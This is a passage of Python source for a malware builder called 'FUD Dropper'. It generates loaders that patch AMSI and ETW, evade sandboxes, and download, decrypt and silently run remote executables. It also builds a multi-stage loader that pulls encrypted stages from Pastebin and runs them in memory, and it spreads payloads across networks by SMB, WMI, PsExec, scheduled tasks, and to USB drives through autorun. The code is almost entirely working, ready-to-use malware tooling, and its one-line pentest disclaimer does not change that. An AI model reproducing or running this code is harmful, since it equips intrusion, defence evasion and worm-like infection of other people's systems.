                stage10_code = f'''import base64,tempfile,subprocess,sys
from cryptography.fernet import Fernet

def exec_payload(enc_data,key):
    try:
        c=Fernet(key)
        ed=base64.b64decode(enc_data.strip())
        db=c.decrypt(ed)
        pd=base64.b64decode(db)
        with tempfile.NamedTemporaryFile(delete=False,suffix='.exe') as tf:
            tf.write(pd);tp=tf.name
        subprocess.Popen([tp],shell=True,creationflags=0x08000000)
    except:pass
'''
                
                # Encrypt and save all stages
                print_status("\n[3/5] Encrypting all stages...", "info")
                stage_files = {}
                stages = {
                    'stage1_amsi_etw': stage1_code,
                    'stage2_process_hollow': stage2_code,
                    'stage3_sandbox': stage3_code,
                    'stage4_env_encrypt': stage4_code,
                    'stage5_smb_spread': stage5_code,
                    'stage6_wmi_spread': stage6_code,
                    'stage7_psexec': stage7_code,
                    'stage8_auto_spread': stage8_code,
                    'stage9_usb_worm': stage9_code,
                }
                
                for idx, (stage_name, code) in enumerate(stages.items(), 1):
                    cipher = Fernet(stage_keys[f'stage{idx}'])
                    encrypted = base64.b64encode(cipher.encrypt(code.encode())).decode()
                    stage_file = stages_dir / f"{stage_name}.txt"
                    with open(stage_file, 'w') as f:
                        f.write(encrypted)
                    stage_files[stage_name] = stage_file
                    print_status(f"  ✓ {stage_name}: {stage_file.name}", "success")
                
                # Save all encryption keys
                print_status("\n[4/5] Saving encryption keys...", "info")
                keys_file = stages_dir / "stage_keys.txt"
                with open(keys_file, 'w') as f:
                    f.write("=" * 70 + "\n")
                    f.write("STAGE ENCRYPTION KEYS\n")
                    f.write("=" * 70 + "\n\n")
                    for idx in range(1, 10):
                        f.write(f"Stage {idx} Key: {stage_keys[f'stage{idx}'].decode()}\n")
                    f.write("\n" + "=" * 70 + "\n")
                print_status(f"✓ Keys saved: {keys_file}", "success")
                
                # Step 5: Enhance the Option 5 loader with multi-stage loading
                print_status("\n[5/5] Enhancing Option 5 loader with stages...", "info")
                
                # Read original loader
                with loader_path.open("r", encoding='utf-8') as f:
                    original_loader = f.read()
                
                # Placeholder URLs
                stage_urls = {f'stage{i}': f"PASTE_STAGE{i}_URL_HERE" for i in range(1, 10)}
                
                # Generate polymorphic variations (minimal)
                import random
                rand_var = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=8))
                rand_num = random.randint(100, 999)
                
                # Create multi-stage enhancement code
                stage_loading_code = f'''
# ==================== MULTI-STAGE ENHANCEMENT ====================
# Added by Option 10 - Loads 9 advanced technique stages

import threading

# Polymorphic var
{rand_var} = {rand_num}

# Stage URLs (UPDATE THESE WITH PASTEBIN RAW URLs)
STAGE_URLS = {{
    1: "{stage_urls['stage1']}", 2: "{stage_urls['stage2']}", 3: "{stage_urls['stage3']}",
    4: "{stage_urls['stage4']}", 5: "{stage_urls['stage5']}", 6: "{stage_urls['stage6']}",
    7: "{stage_urls['stage7']}", 8: "{stage_urls['stage8']}", 9: "{stage_urls['stage9']}"
}}

# Stage Keys (embedded)
STAGE_KEYS = {{
    1: {repr(stage_keys['stage1'])}, 2: {repr(stage_keys['stage2'])}, 3: {repr(stage_keys['stage3'])},
    4: {repr(stage_keys['stage4'])}, 5: {repr(stage_keys['stage5'])}, 6: {repr(stage_keys['stage6'])},
    7: {repr(stage_keys['stage7'])}, 8: {repr(stage_keys['stage8'])}, 9: {repr(stage_keys['stage9'])}
}}

loaded_stages = {{}}

def download_stage(stage_num):
    \"\"\"Download and decrypt a stage\"\"\"
    try:
        import requests, base64
        from cryptography.fernet import Fernet
        
        r = requests.get(STAGE_URLS[stage_num], timeout=10)
        if r.status_code == 200:
            cipher = Fernet(STAGE_KEYS[stage_num])
            decrypted = cipher.decrypt(base64.b64decode(r.text.strip()))
            loaded_stages[stage_num] = decrypted
            return True
    except:
        pass
    return False

def load_stage(num):
    \"\"\"Load and execute a stage in memory\"\"\"
    if download_stage(num) and num in loaded_stages:
        try:
            exec(loaded_stages[num])
        except:
            pass

def init_stages():
    \"\"\"Initialize all stages with priority loading\"\"\"
    import time
    
    # Stage 3 first (sandbox detection) - CRITICAL
    load_stage(3)
    
    # Load AMSI/ETW bypass and env encryption in parallel (high priority)
    t1 = threading.Thread(target=lambda: load_stage(1), daemon=True)  # AMSI/ETW
    t2 = threading.Thread(target=lambda: load_stage(4), daemon=True)  # Env encryption
    t1.start(); t2.start()
    t1.join(); t2.join()
    
    # Load spreading stages in background (lower priority)
    for stage_num in [5, 6, 7, 8, 9]:
        threading.Thread(target=lambda s=stage_num: load_stage(s), daemon=True).start()
    
    time.sleep(0.5)  # Brief delay for stages to initialize

# Initialize stages before main payload execution
init_stages()

# ==================== END MULTI-STAGE ENHANCEMENT ====================

'''
                
                # Insert stage loading before the main execution
                # Find the if __name__ == '__main__': section
                if "if __name__ == '__main__':" in original_loader:
                    parts = original_loader.split("if __name__ == '__main__':")
                    enhanced_loader = parts[0] + stage_loading_code + "\nif __name__ == '__main__':" + parts[1]
                else:
                    # If no main guard, add at the end
                    enhanced_loader = original_loader + "\n" + stage_loading_code
                
                # Save enhanced loader
                enhanced_path = loader_path.parent / f"{loader_path.stem}_ENHANCED.py"
                with enhanced_path.open("w", encoding='utf-8') as f:
                    f.write(enhanced_loader)
                
                print_status(f"✓ Enhanced loader created: {enhanced_path}", "success")
                
                # Summary
                print_status("\n" + "=" * 70, "success")
                print_status("🎉 OPTION 5 LOADER ENHANCED WITH MULTI-STAGE SYSTEM!", "success")
                print_status("=" * 70, "success")
                
                print_status("\n📁 FILES CREATED:", "info")
                print_status(f"  Original loader: {loader_path}", "info")
                print_status(f"  Enhanced loader: {enhanced_path}", "success")
                print_status(f"  Stages directory: {stages_dir}", "info")
                for idx, (name, file) in enumerate(stage_files.items(), 1):
                    print_status(f"    Stage {idx}: {file.name}", "info")
                print_status(f"  Encryption keys: {keys_file}", "warning")
                
                print_status("\n✨ STAGES ADDED:", "info")
                print_status("  Stage 1: AMSI/ETW Bypass (loaded first)", "success")
                print_status("  Stage 2: Process Hollowing (optional)", "success")
                print_status("  Stage 3: Sandbox Detection (blocks if VM)", "success")
                print_status("  Stage 4: Environment Encryption (parallel)", "success")
                print_status("  Stage 5: SMB Network Spread (background)", "success")
                print_status("  Stage 6: WMI Spreading (background)", "success")
                print_status("  Stage 7: PsExec Spreading (background)", "success")
                print_status("  Stage 8: Auto-Spread Engine (background)", "success")
                print_status("  Stage 9: USB Worm (background)", "success")
                
                print_status("\n📋 NEXT STEPS:", "warning")
                print_status("=" * 70, "warning")
                print_status("1. Upload each stage to Pastebin (RAW format):", "info")
                for idx in range(1, 10):
                    print_status(f"   Upload stages/stage{idx}_*.txt → Get RAW URL", "info")
                
                print_status("\n2. Edit the enhanced loader:", "info")
                print_status(f"   File: {enhanced_path}", "info")
                print_status("   Update STAGE_URLS dictionary with Pastebin RAW URLs", "info")
                
                print_status("\n3. Compile the enhanced loader:", "info")
                print_status("   Use Option 5 compilation to compile the enhanced loader", "info")
                
                print_status("\n4. Deploy the final EXE", "info")
                print_status("=" * 70, "warning")
                
                print_status("\n⚡ EXECUTION FLOW:", "info")
                print_status("1. Enhanced loader starts", "info")
                print_status("2. Loads Stage 3 (sandbox check) - exits if VM", "info")
                print_status("3. Loads Stages 1 & 4 in parallel (AMSI/ETW + Env)", "info")
                print_status("4. Loads Stages 5-9 in background (spreading)", "info")
                print_status("5. Executes main payload (from Option 5's URL)", "info")
                print_status("6. All code runs in-memory", "info")
                
                print_status("\n🔒 SECURITY:", "warning")
                print_status("Each stage encrypted with unique Fernet key", "warning")
                print_status("Keys embedded in enhanced loader", "warning")
                print_status(f"Backup keys in: {keys_file}", "warning")
                
                print_status("\n⚠️  WARNING:", "error")
                print_status("This enhances your loader with advanced malware techniques!", "error")
                print_status("Only use in authorized penetration testing!", "error")
                print_status("=" * 70, "success")
                
            except Exception as e:
                print_status(f"Error enhancing loader: {str(e)}", "error")
                import traceback
                print_status(traceback.format_exc(), "error")
        
        # ADVANCED EVASION TECHNIQUES
        elif choice == "11":
            print_status("=== Generate Loader with AMSI/ETW Bypass ===", "info")
            try:
                from advanced_evasion import patch_amsi, patch_etw
                
                api_url = print_status("Enter API URL where payload will be hosted: ", "input")
                key_path = Path(print_status("Enter path to encryption key file: ", "input"))
                if not key_path.exists():
                    raise FileNotFoundError(f"Encryption key file not found: {key_path}")
                
                with open(key_path, "rb") as f:
                    key = f.read()
                
                output_path = print_status("Enter path for loader script (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = Path("loader_amsi_bypass.py")
                else:
                    output_path = Path(output_path)
                
                # Generate loader with AMSI/ETW bypass
                loader_code = f"""
import requests
import base64
from cryptography.fernet import Fernet
import tempfile
import subprocess
import sys
import ctypes
import ctypes.wintypes as wintypes

# AMSI Bypass
def patch_amsi():
    try:
        amsi = ctypes.windll.LoadLibrary("amsi.dll")
        amsi_scan_buffer = ctypes.windll.kernel32.GetProcAddress(amsi._handle, b"AmsiScanBuffer")
        if not amsi_scan_buffer:
            return False
        patch = b"\\xB8\\x57\\x00\\x07\\x80\\xC3"
        old_protect = wintypes.DWORD(0)
        kernel32 = ctypes.windll.kernel32
        if not kernel32.VirtualProtect(amsi_scan_buffer, len(patch), 0x40, ctypes.byref(old_protect)):
            return False
        ctypes.memmove(amsi_scan_buffer, patch, len(patch))
        kernel32.VirtualProtect(amsi_scan_buffer, len(patch), old_protect.value, ctypes.byref(old_protect))
        return True
    except:
        return False

# ETW Bypass
def patch_etw():
    try:
        ntdll = ctypes.windll.ntdll
        etw_event_write = ctypes.windll.kernel32.GetProcAddress(ntdll._handle, b"EtwEventWrite")
        if not etw_event_write:
            return False
        patch = b"\\x33\\xC0\\xC3"
        old_protect = wintypes.DWORD(0)
        kernel32 = ctypes.windll.kernel32
        if not kernel32.VirtualProtect(etw_event_write, len(patch), 0x40, ctypes.byref(old_protect)):
            return False
        ctypes.memmove(etw_event_write, patch, len(patch))
        kernel32.VirtualProtect(etw_event_write, len(patch), old_protect.value, ctypes.byref(old_protect))
        return True
    except:
        return False

# Apply bypasses
patch_amsi()
patch_etw()

# Download and decrypt payload
headers = {{
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
}}
response = requests.get(r'{api_url}', headers=headers, timeout=30)
if response.status_code != 200:
    sys.exit(1)

key = {repr(key)}
cipher = Fernet(key)
encrypted_data = base64.b64decode(response.text.strip())
decrypted_encrypted_base64 = cipher.decrypt(encrypted_data)
payload_data = base64.b64decode(decrypted_encrypted_base64)

# Execute
with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
    temp_file.write(payload_data)
    temp_path = temp_file.name

try:
    subprocess.Popen([temp_path], shell=True)
except Exception as e:
    pass
"""
                
                with output_path.open("w", encoding='utf-8') as f:
                    f.write(loader_code)
                
                print_status(f"Loader with AMSI/ETW bypass generated: {output_path}", "success")
                
                if print_status("Do you want to compile the loader? (y/n): ", "input").lower() == 'y':
                    icon_path = print_status("Enter path to icon file (optional, press Enter to skip): ", "input")
                    if compile_script(output_path, Path(icon_path) if icon_path else None):
                        print_status("Loader compiled successfully!", "success")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "12":
            print_status("=== Generate Loader with Process Hollowing ===", "info")
            try:
                api_url = print_status("Enter API URL where payload will be hosted: ", "input")
                key_path = Path(print_status("Enter path to encryption key file: ", "input"))
                target_process = print_status("Enter target process path (e.g., C:\\\\Windows\\\\System32\\\\svchost.exe): ", "input")
                
                if not target_process.strip():
                    target_process = "C:\\\\Windows\\\\System32\\\\notepad.exe"
                    print_status(f"Using default target: {target_process}", "info")
                
                if not key_path.exists():
                    raise FileNotFoundError(f"Encryption key file not found: {key_path}")
                
                with open(key_path, "rb") as f:
                    key = f.read()
                
                output_path = print_status("Enter path for loader script (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = Path("loader_process_hollowing.py")
                else:
                    output_path = Path(output_path)
                
                print_status("Process hollowing requires advanced implementation. Generating basic template...", "info")
                print_status("Note: Full process hollowing is complex and may require additional tools.", "warning")
                
                # Generate basic template
                loader_code = generate_loader_script(api_url, key)
                
                with output_path.open("w", encoding='utf-8') as f:
                    f.write(loader_code)
                
                print_status(f"Loader template generated: {output_path}", "success")
                print_status("Consider using RunPE or similar techniques for full process hollowing.", "info")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "13":
            print_status("=== Generate Loader with Sandbox Detection ===", "info")
            try:
                from advanced_evasion import detect_sandbox, sleep_obfuscation
                
                api_url = print_status("Enter API URL where payload will be hosted: ", "input")
                key_path = Path(print_status("Enter path to encryption key file: ", "input"))
                
                if not key_path.exists():
                    raise FileNotFoundError(f"Encryption key file not found: {key_path}")
                
                with open(key_path, "rb") as f:
                    key = f.read()
                
                output_path = print_status("Enter path for loader script (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = Path("loader_sandbox_detect.py")
                else:
                    output_path = Path(output_path)
                
                # Generate loader with sandbox detection
                loader_code = f"""
import requests
import base64
from cryptography.fernet import Fernet
import tempfile
import subprocess
import sys
import time
import os
import winreg

def detect_sandbox():
    indicators = 0
    
    # Check CPU count
    if os.cpu_count() < 2:
        indicators += 1
    
    # Check VM files
    vm_files = [
        r"C:\\windows\\System32\\Drivers\\Vmmouse.sys",
        r"C:\\windows\\System32\\Drivers\\vmdum.dll",
    ]
    for vm_file in vm_files:
        if os.path.exists(vm_file):
            indicators += 1
            break
    
    # Sleep timing check
    before = time.time()
    time.sleep(2)
    after = time.time()
    if (after - before) < 1.8:
        indicators += 1
    
    return indicators >= 2

# Detect sandbox
if detect_sandbox():
    sys.exit(0)

# Additional sleep to evade quick analysis
time.sleep(5)

# Download and decrypt payload
headers = {{
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
}}
response = requests.get(r'{api_url}', headers=headers, timeout=30)
if response.status_code != 200:
    sys.exit(1)

key = {repr(key)}
cipher = Fernet(key)
encrypted_data = base64.b64decode(response.text.strip())
decrypted_encrypted_base64 = cipher.decrypt(encrypted_data)
payload_data = base64.b64decode(decrypted_encrypted_base64)

# Execute
with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
    temp_file.write(payload_data)
    temp_path = temp_file.name

try:
    subprocess.Popen([temp_path], shell=True)
except Exception as e:
    pass
"""
                
                with output_path.open("w", encoding='utf-8') as f:
                    f.write(loader_code)
                
                print_status(f"Loader with sandbox detection generated: {output_path}", "success")
                
                if print_status("Do you want to compile the loader? (y/n): ", "input").lower() == 'y':
                    icon_path = print_status("Enter path to icon file (optional, press Enter to skip): ", "input")
                    if compile_script(output_path, Path(icon_path) if icon_path else None):
                        print_status("Loader compiled successfully!", "success")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "14":
            print_status("=== Generate Loader with Environment-Based Encryption ===", "info")
            try:
                exe_path = Path(print_status("Enter path to EXE file to encrypt: ", "input"))
                if not exe_path.exists():
                    raise FileNotFoundError(f"EXE not found: {exe_path}")
                
                from advanced_evasion import encrypt_with_env_key, generate_environment_key
                
                # Read EXE
                with open(exe_path, 'rb') as f:
                    exe_data = f.read()
                
                # Encrypt with environment key
                encrypted_data, salt = encrypt_with_env_key(exe_data)
                
                output_path = print_status("Enter path for loader script (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = Path("loader_env_encrypted.py")
                else:
                    output_path = Path(output_path)
                
                # Generate loader
                loader_code = f"""
import base64
import tempfile
import subprocess
import hashlib
import uuid
import os
import winreg

def generate_environment_key():
    machine_guid = ""
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                            r"SOFTWARE\\Microsoft\\Cryptography", 0,
                            winreg.KEY_READ | winreg.KEY_WOW64_64KEY)
        machine_guid = winreg.QueryValueEx(key, "MachineGuid")[0]
        winreg.CloseKey(key)
    except:
        pass
    
    system_uuid = str(uuid.getnode())
    username = os.environ.get('USERNAME', 'default')
    computername = os.environ.get('COMPUTERNAME', 'default')
    fingerprint = f"{{machine_guid}}|{{system_uuid}}|{{username}}|{{computername}}"
    return hashlib.sha256(fingerprint.encode()).digest()

def decrypt_with_env_key(encrypted_data, salt):
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.backends import default_backend
    
    env_key = generate_environment_key()
    derived_key = hashlib.pbkdf2_hmac('sha256', env_key, salt, 100000, 32)
    
    iv = encrypted_data[:16]
    ciphertext = encrypted_data[16:]
    
    cipher = Cipher(algorithms.AES(derived_key), modes.CBC(iv), backend=default_backend())
    decryptor = cipher.decryptor()
    padded_data = decryptor.update(ciphertext) + decryptor.finalize()
    padding_len = padded_data[-1]
    return padded_data[:-padding_len]

# Encrypted payload (environment-specific)
ENCRYPTED_DATA = {repr(base64.b64encode(encrypted_data).decode())}
SALT = {repr(base64.b64encode(salt).decode())}

try:
    encrypted = base64.b64decode(ENCRYPTED_DATA)
    salt = base64.b64decode(SALT)
    
    payload_data = decrypt_with_env_key(encrypted, salt)
    
    with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
        temp_file.write(payload_data)
        temp_path = temp_file.name
    
    subprocess.Popen([temp_path], shell=True)
except Exception as e:
    pass
"""
                
                with output_path.open("w", encoding='utf-8') as f:
                    f.write(loader_code)
                
                print_status(f"Environment-encrypted loader generated: {output_path}", "success")
                print_status("This payload will ONLY run on the current machine!", "warning")
                
                if print_status("Do you want to compile the loader? (y/n): ", "input").lower() == 'y':
                    icon_path = print_status("Enter path to icon file (optional, press Enter to skip): ", "input")
                    if compile_script(output_path, Path(icon_path) if icon_path else None):
                        print_status("Loader compiled successfully!", "success")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "15":
            print_status("=== Generate Loader with ALL Evasion Techniques ===", "info")
            try:
                api_url = print_status("Enter API URL where payload will be hosted: ", "input")
                key_path = Path(print_status("Enter path to encryption key file: ", "input"))
                
                if not key_path.exists():
                    raise FileNotFoundError(f"Encryption key file not found: {key_path}")
                
                with open(key_path, "rb") as f:
                    key = f.read()
                
                output_path = print_status("Enter path for loader script (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = Path("loader_full_evasion.py")
                else:
                    output_path = Path(output_path)
                
                # Generate comprehensive loader
                loader_code = f"""
import requests
import base64
from cryptography.fernet import Fernet
import tempfile
import subprocess
import sys
import time
import os
import winreg
import ctypes
import ctypes.wintypes as wintypes

# AMSI Bypass
def patch_amsi():
    try:
        amsi = ctypes.windll.LoadLibrary("amsi.dll")
        amsi_scan_buffer = ctypes.windll.kernel32.GetProcAddress(amsi._handle, b"AmsiScanBuffer")
        if not amsi_scan_buffer:
            return False
        patch = b"\\xB8\\x57\\x00\\x07\\x80\\xC3"
        old_protect = wintypes.DWORD(0)
        kernel32 = ctypes.windll.kernel32
        if not kernel32.VirtualProtect(amsi_scan_buffer, len(patch), 0x40, ctypes.byref(old_protect)):
            return False
        ctypes.memmove(amsi_scan_buffer, patch, len(patch))
        kernel32.VirtualProtect(amsi_scan_buffer, len(patch), old_protect.value, ctypes.byref(old_protect))
        return True
    except:
        return False

# ETW Bypass
def patch_etw():
    try:
        ntdll = ctypes.windll.ntdll
        etw_event_write = ctypes.windll.kernel32.GetProcAddress(ntdll._handle, b"EtwEventWrite")
        if not etw_event_write:
            return False
        patch = b"\\x33\\xC0\\xC3"
        old_protect = wintypes.DWORD(0)
        kernel32 = ctypes.windll.kernel32
        if not kernel32.VirtualProtect(etw_event_write, len(patch), 0x40, ctypes.byref(old_protect)):
            return False
        ctypes.memmove(etw_event_write, patch, len(patch))
        kernel32.VirtualProtect(etw_event_write, len(patch), old_protect.value, ctypes.byref(old_protect))
        return True
    except:
        return False

# Sandbox Detection
def detect_sandbox():
    indicators = 0
    if os.cpu_count() < 2:
        indicators += 1
    vm_files = [r"C:\\windows\\System32\\Drivers\\Vmmouse.sys"]
    for vm_file in vm_files:
        if os.path.exists(vm_file):
            indicators += 1
            break
    before = time.time()
    time.sleep(2)
    after = time.time()
    if (after - before) < 1.8:
        indicators += 1
    return indicators >= 2

# Apply all bypasses
if detect_sandbox():
    sys.exit(0)

patch_amsi()
patch_etw()

# Sleep obfuscation
time.sleep(3)

# Download and decrypt payload
headers = {{
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
}}
response = requests.get(r'{api_url}', headers=headers, timeout=30)
if response.status_code != 200:
    sys.exit(1)

key = {repr(key)}
cipher = Fernet(key)
encrypted_data = base64.b64decode(response.text.strip())
decrypted_encrypted_base64 = cipher.decrypt(encrypted_data)
payload_data = base64.b64decode(decrypted_encrypted_base64)

# Execute
with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
    temp_file.write(payload_data)
    temp_path = temp_file.name

try:
    subprocess.Popen([temp_path], shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
except Exception as e:
    pass
"""
                
                with output_path.open("w", encoding='utf-8') as f:
                    f.write(loader_code)
                
                print_status(f"Full evasion loader generated: {output_path}", "success")
                print_status("Includes: AMSI bypass, ETW bypass, sandbox detection, sleep obfuscation", "success")
                
                if print_status("Do you want to compile the loader? (y/n): ", "input").lower() == 'y':
                    icon_path = print_status("Enter path to icon file (optional, press Enter to skip): ", "input")
                    if compile_script(output_path, Path(icon_path) if icon_path else None):
                        print_status("Loader compiled successfully!", "success")
                
            except Exception as e:
                print_status(str(e), "error")
        
        # NETWORK SPREADING
        elif choice == "16":
            print_status("=== Configure Network Spreading ===", "info")
            try:
                from network_spreading import NetworkSpreader
                
                payload_path = Path(print_status("Enter path to payload EXE: ", "input"))
                if not payload_path.exists():
                    raise FileNotFoundError(f"Payload not found: {payload_path}")
                
                spreader = NetworkSpreader(str(payload_path))
                
                print_status("Available spreading methods:", "info")
                print("1. SMB (File share + remote execution)")
                print("2. WMI (Windows Management Instrumentation)")
                print("3. PsExec-style (Service creation)")
                print("4. Scheduled Task")
                print("5. All methods")
                
                method_choice = print_status("Select method (1-5): ", "input")
                
                methods = {
                    '1': ['smb'],
                    '2': ['wmi'],
                    '3': ['psexec'],
                    '4': ['task'],
                    '5': ['smb', 'wmi', 'psexec', 'task']
                }
                
                selected_methods = methods.get(method_choice, ['smb'])
                
                target_ip = print_status("Enter target IP (or press Enter to scan network): ", "input")
                
                if target_ip.strip():
                    # Single target
                    username = print_status("Enter username: ", "input")
                    password = print_status("Enter password: ", "input")
                    
                    for method in selected_methods:
                        print_status(f"Attempting {method} spreading to {target_ip}...", "info")
                        if method == 'smb':
                            success = spreader.spread_via_smb(target_ip, username, password)
                        elif method == 'wmi':
                            success = spreader.spread_via_wmi(target_ip, username, password)
                        elif method == 'psexec':
                            success = spreader.spread_via_psexec(target_ip, username, password)
                        elif method == 'task':
                            success = spreader.spread_via_scheduled_task(target_ip, username, password)
                        
                        if success:
                            print_status(f"Successfully spread via {method}!", "success")
                            break
                    
                else:
                    print_status("Network spreading configured. Use option 18 to auto-spread.", "info")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "17":
            print_status("=== Test Network Scan ===", "info")
            try:
                from network_spreading import NetworkSpreader
                
                subnet = print_status("Enter subnet (CIDR, e.g., 192.168.1.0/24) or press Enter for local: ", "input")
                if not subnet.strip():
                    subnet = None
                
                spreader = NetworkSpreader("dummy.exe")  # Dummy path for scanning
                hosts = spreader.scan_network(subnet)
                
                if hosts:
                    print_status(f"Found {len(hosts)} alive hosts:", "success")
                    for host in hosts:
                        print(f"  - {host}")
                else:
                    print_status("No hosts found", "warning")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "18":
            print_status("=== Auto-Spread on Network ===", "info")
            print_status("WARNING: This will attempt to spread to all discovered hosts!", "warning")
            confirm = print_status("Type 'YES' to confirm: ", "input")
            
            if confirm != "YES":
                print_status("Operation cancelled", "info")
            else:
                try:
                    from network_spreading import NetworkSpreader
                    
                    payload_path = Path(print_status("Enter path to payload EXE: ", "input"))
                    if not payload_path.exists():
                        raise FileNotFoundError(f"Payload not found: {payload_path}")
                    
                    spreader = NetworkSpreader(str(payload_path))
                    
                    subnet = print_status("Enter subnet (CIDR) or press Enter for local: ", "input")
                    if not subnet.strip():
                        subnet = None
                    
                    print_status("Starting auto-spread operation...", "info")
                    stats = spreader.auto_spread(subnet=subnet)
                    
                    print_status("Auto-spread complete!", "success")
                    print(f"Targets found: {stats.get('targets_found', 0)}")
                    print(f"Infected: {stats.get('infected', 0)}")
                    print(f"Failed: {stats.get('failed', 0)}")
                    print(f"Methods used: {stats.get('methods_used', {})}")
                    
                except Exception as e:
                    print_status(str(e), "error")
        
        elif choice == "19":
            print_status("=== Create USB Spreader ===", "info")
            try:
                from network_spreading import NetworkSpreader
                
                payload_path = Path(print_status("Enter path to payload EXE: ", "input"))
                if not payload_path.exists():
                    raise FileNotFoundError(f"Payload not found: {payload_path}")
                
                spreader = NetworkSpreader(str(payload_path))
                
                autorun = print_status("Create autorun.inf? (y/n): ", "input").lower() == 'y'
                
                if spreader.spread_via_usb(autorun):
                    print_status("USB spreader created successfully!", "success")
                    print_status("Payload copied to all removable drives", "success")
                    if autorun:
                        print_status("Autorun.inf created for automatic execution", "success")
                else:
                    print_status("No removable drives found or operation failed", "warning")
                
            except Exception as e:
                print_status(str(e), "error")
        
        elif choice == "20":
            print_status("Exiting FUD Dropper. Goodbye!", "success")
            break

        else:
            print_status("Invalid option. Please try again.", "error")
        
        time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print_status("\nExiting due to user interrupt.", "info")
    except Exception as e:
        print_status(f"Fatal error: {str(e)}", "error")
